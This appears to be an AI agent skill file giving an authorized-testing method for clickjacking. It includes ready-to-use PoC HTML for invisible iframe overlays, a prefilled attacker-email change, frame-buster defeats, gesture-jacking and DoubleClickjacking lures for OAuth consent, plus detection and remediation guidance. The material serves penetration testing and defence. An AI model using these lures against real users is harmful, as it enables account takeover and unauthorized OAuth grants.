---
name: godmode-clickjacking
description: "Clickjacking / UI-redress testing for authorized web engagements: iframe framing attacks and overlays, X-Frame-Options and CSP frame-ancestors detection and bypass (missing/misconfigured headers, precedence quirks, frame-buster defeats), drag-and-drop data exfiltration, XSSI/text-field injection overlays, the 2024 gesture-jacking / Cross-Window Forgery technique (fragment-focus + held keypress) and the 2024/2025 DoubleClickjacking technique (double-click timing to defeat X-Frame-Options, SameSite and framing busters for OAuth-consent / one-click actions). Includes ready-to-use PoC HTML generation. Load when a sensitive action can be triggered by a single interaction and framing/UI-redress protections may be missing or bypassable. Companion arsenal.md (PoC templates) and bypasses.md (framing-header + buster defeat tree)."
version: "1.1.0"
last_verified: "2026-12-25"
category: web
surface: "Web application (browser UI)"
severity: medium
difficulty: intermediate
triggers:
  - "clickjacking"
  - "ui redress"
  - "ui redressing"
  - "x-frame-options"
  - "frame-ancestors"
  - "iframe overlay"
  - "doubleclickjacking"
  - "double click hijack"
tags:
  - clickjacking
  - web
  - client-side
  - ui-redress
  - framing
mitre:
  - T1189
cwe:
  - CWE-1021
  - CWE-451
owasp:
  - "A05:2021"
  - "WSTG-CLNT-09"
capec:
  - CAPEC-103
  - CAPEC-587
tools:
  - burp-suite
  - clickjacking-poc-generator
  - caido
prerequisites:
  - godmode-rules-of-engagement
related:
  - godmode-csrf
  - godmode-xss
  - godmode-open-redirect
  - godmode-oauth
authorization: required
sources:
  - title: "PortSwigger Web Security Academy — Clickjacking (UI redressing)"
    url: "https://portswigger.net/web-security/clickjacking"
    kind: docs
  - title: "OWASP — Clickjacking Defense Cheat Sheet"
    url: "https://cheatsheetseries.owasp.org/cheatsheets/Clickjacking_Defense_Cheat_Sheet.html"
    kind: standard
  - title: "OWASP WSTG — Testing for Clickjacking (WSTG-CLNT-09)"
    url: "https://owasp.org/www-project-web-security-testing-guide/stable/4-Web_Application_Security_Testing/11-Client-side_Testing/09-Testing_for_Clickjacking"
    kind: standard
  - title: "The Hacker News — New 'DoubleClickjacking' exploit bypasses clickjacking protections"
    url: "https://thehackernews.com/2025/01/new-doubleclickjacking-exploit-bypasses.html"
    date: "2025-01"
    kind: research
  - title: "Bitdefender — Emerging 'DoubleClickjacking' threat exploits double-clicks for account hijacking"
    url: "https://www.bitdefender.com/en-us/blog/hotforsecurity/emerging-doubleclickjacking-threat-exploits-double-clicks-for-account-hijacking"
    date: "2025-01"
    kind: blog
  - title: "MDN — Clickjacking"
    url: "https://developer.mozilla.org/en-US/docs/Glossary/Clickjacking"
    kind: docs
  - title: "MDN — CSP: frame-ancestors"
    url: "https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Content-Security-Policy/frame-ancestors"
    kind: docs
  - title: "textslashplain (Eric Lawrence) — Attacker Techniques: Gesture-Jacking"
    url: "https://textslashplain.com/2024/03/27/attacker-techniques-gesture-jacking/"
    date: "2024-03"
    kind: research
  - title: "The Register — Clickjacking heir 'gesture-jacking' / cross-window forgery"
    url: "https://www.theregister.com/2024/04/03/clickjacking_heir_gesture_jacking/"
    date: "2024-04"
    kind: blog
---

# Clickjacking (UI Redressing) — Offensive Testing Methodology

Clickjacking tricks a victim into clicking something other than what they perceive: the target site is framed (or windowed) and a decoy UI is overlaid so a real, authenticated click lands on a sensitive control — "delete account," "authorize app," "transfer funds," "make public." It's medium severity on its own, but on sensitive one-click actions (OAuth "Allow," 2FA disable, email change) it's effectively a UI-driven CSRF that survives token and SameSite defenses. The 2024/2025 **DoubleClickjacking** technique revived the class by defeating the framing headers most sites rely on.

> **Authorization:** PoCs trigger real actions in the victim's authenticated session. Host PoCs only on infrastructure you control, test only against your own accounts within scope, and never deliver a PoC to a real user. See `godmode-rules-of-engagement`.

## Quick Workflow

1. **Find sensitive one-interaction actions:** account deletion, email/password change, 2FA disable, OAuth consent "Allow," privacy toggle, money transfer, role grant — anything completed by a single click (or two) after the user is already logged in.
2. **Check framing defenses** on each such page: `X-Frame-Options` and CSP `frame-ancestors`. Missing/misconfigured → classic clickjacking.
3. **If framing is blocked**, evaluate bypasses (header gaps on sub-paths, precedence/typos, frame-buster defeats) and the **DoubleClickjacking** path (which doesn't need to frame the page at all).
4. **Build a PoC** (iframe overlay, or the double-click window dance) that aligns the decoy over the real control.
5. **Confirm the action fires** in a logged-in test session; capture the result.
6. **Report** with the specific missing header and a secure config.

---

## Reconnaissance & Surface Mapping

```bash
# Inspect framing headers on the sensitive page (and its sub-paths — coverage is often uneven):
curl -sD - -o /dev/null https://target.example/account/delete | \
  grep -iE 'x-frame-options|content-security-policy'

# What you want to see is their ABSENCE or a weak value:
#   X-Frame-Options: DENY|SAMEORIGIN            -> framing blocked (for XFO-respecting browsers)
#   Content-Security-Policy: frame-ancestors 'none'|'self'|https://trusted  -> framing blocked
#   (neither present) -> framable -> classic clickjacking candidate
```

Map which sensitive routes carry the headers and which don't — error pages, legacy paths, API-rendered views, and `*.target.example` subdomains frequently omit them.

---

## Detection & Triage

```text
For each sensitive one-click action page:
├─ No X-Frame-Options AND no frame-ancestors        -> FRAMABLE: classic clickjacking. Build overlay PoC.
├─ X-Frame-Options only (no CSP)                     -> blocked in XFO-respecting browsers; but XFO is
│                                                       inconsistently implemented & has no ALLOW-FROM in
│                                                       modern browsers -> test actual target browsers; CSP is the real control.
├─ frame-ancestors 'self'/'none'/allowlist          -> framing blocked by modern browsers; consider
│                                                       DoubleClickjacking (no framing required).
├─ Headers present on the PAGE but missing on a
│   sub-resource / sibling route that also acts      -> frame the unprotected route.
└─ Relies on JS frame-busting only                   -> defeat the buster (sandbox, 204, etc.).
```

Quick framability test — drop the target in an iframe locally and see if it renders:

```html
<iframe src="https://target.example/account/delete" width="1000" height="700"></iframe>
<!-- If the frame loads the real page, it's framable. If blank/refused, headers are enforced. -->
```

---

## Exploitation

### Classic overlay clickjacking

Frame the target, lower its opacity, and float a decoy that lures the click to sit exactly over the sensitive button.

```html
<!DOCTYPE html>
<style>
  #target { position:absolute; top:0; left:0; width:1000px; height:700px;
            opacity:0.0001; z-index:2; }            /* invisible but clickable */
  #decoy  { position:absolute; z-index:1;
            /* position the lure under where the real button will be */ }
</style>
<div id="decoy">
  <h1>You won! Click "Claim prize"</h1>
  <button style="position:absolute; top:330px; left:430px;">Claim prize</button>
</div>
<iframe id="target" src="https://target.example/account/delete"></iframe>
<script>
  // Tune top/left of #target so the real "Confirm delete" button lands under the decoy button.
</script>
```

Burp generates these: select the request → **Clickbandit** (Burp's clickjacking PoC tool) to visually align the overlay.

### Prefilled-form / parameter clickjacking

If the sensitive action takes parameters via GET, prefill them so a single framed click submits attacker-chosen values (e.g. change email to `attacker@evil.test`):

```html
<iframe src="https://target.example/account/email?email=attacker@evil.test"></iframe>
<!-- overlay a decoy over the "Update" button; one click commits the attacker's email -->
```

### Frame-buster defeats (JS-only protection)

If the page only uses JavaScript frame-busting (`if (top != self) top.location = self.location`), defeat it:

```html
<!-- sandbox without allow-top-navigation blocks the buster's attempt to navigate top -->
<iframe src="https://target.example/..." sandbox="allow-forms allow-scripts"></iframe>
<!-- (note: omitting allow-same-origin may break the app; tune to what the action needs) -->

<!-- Alternative: onbeforeunload / 204 trick to cancel the buster's navigation -->
```

Modern frame-busting with `frame-ancestors` can't be defeated this way — use DoubleClickjacking instead.

### Gesture-jacking / Cross-Window Forgery (2024) — the precursor to DoubleClickjacking

Yibelo's earlier technique (also documented by Eric Lawrence) exploits a browser behavior: when a URL has a fragment `#id`, the browser **focuses the first element whose `id` matches**, so keyboard input is directed to it. The attacker lures the victim to **hold Enter or Space** on an innocuous decoy (e.g. "hold the key to prove you're human"); the attacker then opens the sensitive target in a popup navigated to `#confirmButtonId`, so the still-active keypress activates that focused button.

```html
<!-- Gesture-jacking — conceptual PoC. Authorized testing only. -->
<h1>Hold the SPACE key to verify you are human...</h1>
<script>
addEventListener('keydown', e => {
  if (e.key === ' ' || e.key === 'Enter') {
    // Open the sensitive action with a fragment that focuses its confirm button by id.
    window.open('https://target.example/oauth/authorize?client_id=ATTACKER&...#allow-button', '_blank');
    // The victim's held keypress lands on the now-focused "#allow-button".
  }
});
</script>
```

Why it works and how to kill it: the fragment-focus behavior is intended and browser vendors have no plans to change it, so the defense is app-side — **remove `id` attributes from critical buttons or randomize them per page load**, require a deliberate click (not keyboard activation) for sensitive confirms, and use `frame-ancestors`. Reported against sites like Coinbase and Yahoo for a logged-in victim. This is the conceptual parent of DoubleClickjacking.

### DoubleClickjacking (2024/2025) — defeats X-Frame-Options, frame-ancestors and SameSite

Researcher Paulos Yibelo's technique exploits the *timing between the two clicks of a double-click* and does **not require framing the target**, so it sidesteps `X-Frame-Options`, CSP `frame-ancestors`, and SameSite cookies. The victim double-clicks on an innocuous decoy (often a fake CAPTCHA); between the first and second click the attacker swaps what sits under the cursor so the **second click lands on a sensitive button on the real site** (e.g. OAuth "Authorize").

```html
<!-- DoubleClickjacking — conceptual PoC. Authorized testing only. -->
<!-- lure.html on attacker origin -->
<button id="start">Verify you are human (double-click)</button>
<script>
document.getElementById('start').addEventListener('mousedown', () => {
  // 1) open a new top-level window to the sensitive target action (e.g. OAuth consent)
  const w = window.open('https://target.example/oauth/authorize?client_id=ATTACKER&...', '_blank');
  // 2) the lure page itself now navigates away (or shows an overlay) so the FIRST click is "used up"
  //    on the decoy, and the window with the sensitive "Allow" button rises under the cursor.
  // 3) the victim's SECOND click of the double-click lands on the target's "Allow"/"Confirm" button,
  //    which sits where the decoy button was.
  // Because the sensitive page is a real top-level window (not framed) and the victim really clicks it,
  // X-Frame-Options / frame-ancestors / SameSite do not apply.
  setTimeout(() => { location.href = 'https://attacker.example/done'; }, 0);
});
</script>
```

Why it bypasses the usual defenses:
- **Not framed** → `X-Frame-Options` and `frame-ancestors` are irrelevant (they only govern framing).
- **Real top-level navigation + real user click** → `SameSite` cookies are sent and the click is genuine, so anti-CSRF and SameSite don't help.
- The only reliable mitigations are **client-side**: disable the sensitive button until a verified gesture (real mousemove/keydown), or browser-level protection against rapid window-switching during a double-click. Yibelo reported it works against OAuth consent, browser crypto-wallet prompts, and (via double-tap) mobile.

Treat this as the go-to when `frame-ancestors`/`X-Frame-Options` block classic framing but the target has a sensitive **one-click** confirmation (OAuth "Allow," "Confirm," "Authorize," wallet "Sign").

### Drag-and-drop exfiltration / text-field injection

Clickjacking generalizes to other gestures. With a framed (opacity-reduced) target, lure the victim to **drag** a token from the framed page into an attacker-controlled drop zone, or to type into a hidden field (keystroke redirection). Useful where a sensitive value is visible/selectable in the framed app. Historically tied to cross-site data access; feasibility depends on current browser drag-and-drop restrictions — verify on the target browser.

### XSSI / cross-site script inclusion overlap

Where a sensitive endpoint returns data as executable JS/JSONP, including it cross-site can leak it without framing — a separate class, but often found alongside weak framing posture. Triage with `godmode-cors`/`godmode-xss`.

---

## Payload Arsenal

Curated PoC templates covering the framing and no-framing paths. The **full set** — opacity/overlay scaffolds with precise alignment, nested-iframe and sandbox frame-buster defeats, the complete DoubleClickjacking and gesture-jacking scaffolds, drag-and-drop exfil, and per-action prefill templates — is in [`arsenal.md`](arsenal.md). Fire only at test accounts you own, hosted on your own origin.

```html
<!-- 1. Classic opacity overlay: invisible target on top, decoy lure underneath -->
<style>#t{position:absolute;top:0;left:0;width:1000px;height:700px;opacity:.0001;z-index:2}
#d{position:absolute;z-index:1}</style>
<div id="d"><button style="position:absolute;top:330px;left:430px">Claim prize</button></div>
<iframe id="t" src="https://target.example/account/delete"></iframe>

<!-- 2. Prefilled-parameter clickjacking (GET-driven sensitive action) -->
<iframe src="https://target.example/account/email?email=attacker@evil.test"></iframe>

<!-- 3. Frame-buster defeat (JS-only busting): sandbox without allow-top-navigation -->
<iframe src="https://target.example/..." sandbox="allow-forms allow-scripts"></iframe>
```

```html
<!-- 4. DoubleClickjacking (no framing; defeats XFO / frame-ancestors / SameSite) -->
<button id="s">Verify you are human (double-click)</button>
<script>
document.getElementById('s').addEventListener('mousedown', () => {
  const w = window.open('https://target.example/oauth/authorize?client_id=ATTACKER&...', '_blank');
  setTimeout(() => { location.href = 'https://attacker.example/done'; }, 0);
});
</script>

<!-- 5. Gesture-jacking (held keypress + #fragment focus; no framing) -->
<script>addEventListener('keydown', e => { if(e.key===' '||e.key==='Enter')
  window.open('https://target.example/oauth/authorize?...#allow-button','_blank'); });</script>
```

---

## Current Techniques & Recent CVEs

Keep this table dated and sourced; refresh on every `last_verified` bump.

| Date | Technique | Applies to | Notes / Source |
|---|---|---|---|
| 2024-12 / 2025-01 | **DoubleClickjacking** — double-click timing + window swap; no framing, so defeats X-Frame-Options, CSP frame-ancestors, and SameSite | Sensitive one-click actions (OAuth consent, wallet sign, settings) | Yibelo, via The Hacker News / Bitdefender; mitigate client-side (disable button until gesture verified) |
| ongoing | **Header coverage gaps** — framing headers present on main page but missing on sub-paths/legacy/API views/subdomains | Inconsistent header deployment | OWASP / PortSwigger |
| ongoing | **XFO inconsistency** — `ALLOW-FROM` is obsolete, XFO unevenly implemented; `frame-ancestors` is the authoritative control (and overrides XFO where both set) | Older/edge browsers | MDN frame-ancestors; OWASP cheat sheet |
| ongoing | **Frame-buster defeats** — `sandbox` without `allow-top-navigation`, onbeforeunload/204 cancels | JS-only frame-busting | PortSwigger clickjacking |
| 2024-03 | **Gesture-jacking / Cross-Window Forgery** — `#id` fragment focuses a button; a held Enter/Space on the decoy activates it in a popped target window; no framing, SameSite irrelevant | Sites with id'd sensitive buttons (reported: Coinbase, Yahoo) | Yibelo; Eric Lawrence (textslashplain); The Register. Fix: remove/randomize button `id`, require click not keypress |
| ongoing | **Browser/vendor stance** — fragment-focus and rapid window-switch are "intended"; no shipped browser header yet (a `Double-Click-Protection`-style header was only *proposed*) — mitigation remains client-side | All major browsers | The Hacker News / CyberInsider; disable sensitive buttons until a verified gesture |

Don't invent CVE numbers; cite the vendor advisory for any product-specific clickjacking CVE. Gesture-jacking and DoubleClickjacking are recent and browser-behavior-dependent — confirm current browser behavior and cite the original disclosure.

---

## Bypass Playbook

The **full framing-defense bypass tree** — every XFO/CSP gap and precedence quirk, the complete frame-buster defeat catalogue, and the no-framing escalation path (gesture-jacking → DoubleClickjacking) with the exact control each defeats — is in [`bypasses.md`](bypasses.md).

```text
# Framing-header bypass checklist:
- Is the header on EVERY sensitive route? (test /account/delete, /settings, API-rendered confirmations,
  legacy paths, and sibling SUBDOMAINS — coverage is frequently uneven)
- XFO only, no CSP? -> some browsers/edge cases still frame; frame-ancestors is the real control
- frame-ancestors typo'd (frame-ancestor, missing directive) or set to a broad allowlist you can satisfy
- Report-Only CSP (Content-Security-Policy-Report-Only) does NOT enforce -> still framable
- frame-ancestors present but action reachable via a DIFFERENT endpoint without it
- XFO ALLOW-FROM relied on (obsolete, ignored by modern browsers) -> effectively no protection
# When framing is genuinely blocked everywhere (no-framing escalation):
- gesture-jacking: held Enter/Space + #id fragment focus on a popped target window
- DoubleClickjacking: double-click timing + window swap (no framing required)
```

---

## Proving Impact (Safe PoC)

- Use a **logged-in test account you own** and a **benign, reversible** sensitive action (toggle a profile setting, change the test account's email to another address you control, authorize a test OAuth app you registered), then revert.
- Capture: the PoC HTML (hosted on your own origin), a screen recording of the decoy → real action, and the **resulting server-side change** (setting toggled / app authorized), with timestamps.
- For DoubleClickjacking, record the double-click and the authorized-consent result on your own test OAuth client.
- Never host the PoC on target infrastructure and never run it against a real user's session.

## Detection / Defender View

- **In logs/telemetry:** sensitive actions whose referrer is an external origin (classic framing leaves a cross-origin referrer on sub-requests); OAuth authorizations / setting changes completed with abnormal timing right after a window-open from an external site (DoubleClickjacking signature); the same action triggered via an endpoint that lacks framing headers.
- **Signatures/queries:** monitor for sensitive routes served **without** `X-Frame-Options`/`frame-ancestors`; alert on `Content-Security-Policy-Report-Only` being relied on for anti-framing; flag OAuth consents with no interstitial confirmation.
- **Hunt:** header-coverage audits across all routes/subdomains; pages that rely on JS frame-busting; one-click sensitive actions with no gesture verification or re-authentication.

## Remediation

- **Set CSP `frame-ancestors`** on **every** response that can perform or confirm a sensitive action: `Content-Security-Policy: frame-ancestors 'none'` (or `'self'`/explicit allowlist). This is the authoritative, modern anti-framing control and overrides `X-Frame-Options` where both are present.
- **Also send `X-Frame-Options: DENY` (or `SAMEORIGIN`)** for legacy-browser coverage; do not use the obsolete `ALLOW-FROM`.
- **Ensure consistent coverage** — apply the headers globally (gateway/middleware), including API-rendered confirmations, error pages, legacy routes, and all subdomains; don't rely on `Report-Only`.
- **Defend against DoubleClickjacking (client-side):** disable sensitive buttons until a trusted user gesture is observed (real `mousemove`/`keydown` on the page), require a deliberate second step or re-authentication for high-impact actions, and avoid single-/double-click-only confirmation for OAuth consent and wallet signing. Add interstitial confirmation pages for consent flows.
- **Harden cookies** (`SameSite=Lax`/`Strict`) as defence-in-depth — necessary but, per DoubleClickjacking, not sufficient alone.
- **Avoid GET-triggered state changes** and prefill-by-URL sensitive actions.

## Engagement Cheatsheet

```text
# 1. List sensitive one-click actions (delete, email/pw change, 2FA off, OAuth Allow, transfer).
# 2. curl the headers: X-Frame-Options / CSP frame-ancestors present & correct on EVERY such route?
# 3. Missing/weak? -> iframe overlay PoC (Burp Clickbandit); prefill params if GET-driven.
# 4. frame-ancestors enforced everywhere? -> DoubleClickjacking for one-click actions (no framing).
# 5. JS-only frame-buster? -> sandbox / 204 / onbeforeunload defeat.
# 6. Fire against YOUR test account, capture the server-side change, revert; report frame-ancestors fix.
```

## Pitfalls & OPSEC

- **`frame-ancestors` overrides `X-Frame-Options`** in modern browsers — judge the real protection by the CSP, and test the actual browsers your target's users have.
- **`Content-Security-Policy-Report-Only` does not block framing** — a site relying on it is still vulnerable.
- **Classic clickjacking is often triaged low** unless you prove a high-impact action; lead with the concrete action (OAuth ATO, 2FA disable).
- **DoubleClickjacking needs a sensitive one-click action and user double-click** — it won't help against multi-step confirmations with gesture checks; and it's a newer technique, so confirm current browser behaviour and cite the disclosure.
- **Don't run PoCs against real users** or host them on the target — that's an actual attack, not a test.
- **Verify the action actually fired** (server-side change), not just that the overlay aligned.

## Key References

- CWE-1021 (improper restriction of rendered UI layers / UI redress), CWE-451 (UI misrepresentation of critical info); OWASP A05:2021; WSTG-CLNT-09; CAPEC-103 (clickjacking), CAPEC-587; ATT&CK T1189.
- PortSwigger Web Security Academy — Clickjacking (UI redressing) — https://portswigger.net/web-security/clickjacking
- OWASP — Clickjacking Defense Cheat Sheet — https://cheatsheetseries.owasp.org/cheatsheets/Clickjacking_Defense_Cheat_Sheet.html
- OWASP WSTG — Testing for Clickjacking — https://owasp.org/www-project-web-security-testing-guide/
- The Hacker News — New "DoubleClickjacking" exploit bypasses clickjacking protections (2025) — https://thehackernews.com/2025/01/new-doubleclickjacking-exploit-bypasses.html
- Bitdefender — Emerging "DoubleClickjacking" threat (2025) — https://www.bitdefender.com/en-us/blog/hotforsecurity/emerging-doubleclickjacking-threat-exploits-double-clicks-for-account-hijacking
- MDN — Clickjacking, and CSP frame-ancestors — https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Content-Security-Policy/frame-ancestors
